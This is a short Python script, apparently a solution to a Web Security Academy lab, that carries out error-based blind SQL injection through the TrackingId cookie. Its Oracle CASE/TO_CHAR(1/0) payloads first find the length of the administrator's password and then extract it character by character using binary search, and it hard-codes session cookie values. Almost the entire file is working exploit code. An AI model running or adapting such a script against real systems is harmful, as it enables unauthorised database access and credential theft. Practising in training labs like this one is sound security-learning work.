import requests

TARGET_URL = "https://0ab9007503b01a6880db124d0091001b.web-security-academy.net/"
SESSION_COOKIE = "eufQUhgD07Ow4e7MVkFxxwLN6kiURSqS"
COOKIE = "SQwDiI1zWTOLgMTz"
CHECK_TRUE = "Server Error"

USER_TABLE = "users"
USERNAME = "username"
PASSWORD = "password"
ADMINISTRATOR = "administrator"

def send_payload(payload):
    tracking = COOKIE + payload
    cookies = {
        "session": SESSION_COOKIE,
        "TrackingId": tracking,
    }
    return CHECK_TRUE in requests.get(TARGET_URL, cookies=cookies).text

def get_password_length():
    length = 1
    while True:
        condition = f"'||(SELECT CASE WHEN LENGTH(password)>{length} THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'"
        if not send_payload(condition):
            return length
        length+=1
    return length 

def bin_search(position):
    low, high = 32, 126
    while low < high:
        mid = (low + high) // 2
        payload = f"'||(SELECT CASE WHEN SUBSTR(password,{position},1)>'{chr(mid)}' THEN TO_CHAR(1/0) ELSE '' END FROM {USER_TABLE} WHERE {USERNAME}='{ADMINISTRATOR}')||'"
        if send_payload(payload):
            low = mid + 1
        else:
            high = mid
    return chr(low)

def extract_password(len):
    length = len
    password = ""
    for pos in range(1, length + 1):
        char = bin_search(pos)
        print(char)
        password += char
    return password

init_payload = "'||(SELECT '' FROM dual)||'"
if send_payload(init_payload):
    print("exiting")
    exit() 
print(f"Initial Payload: {send_payload(init_payload)}")
length = get_password_length()
print(length)
if length != None:
    print(f"Password: {extract_password(length)}")
else:
    print("Password length not found in range")
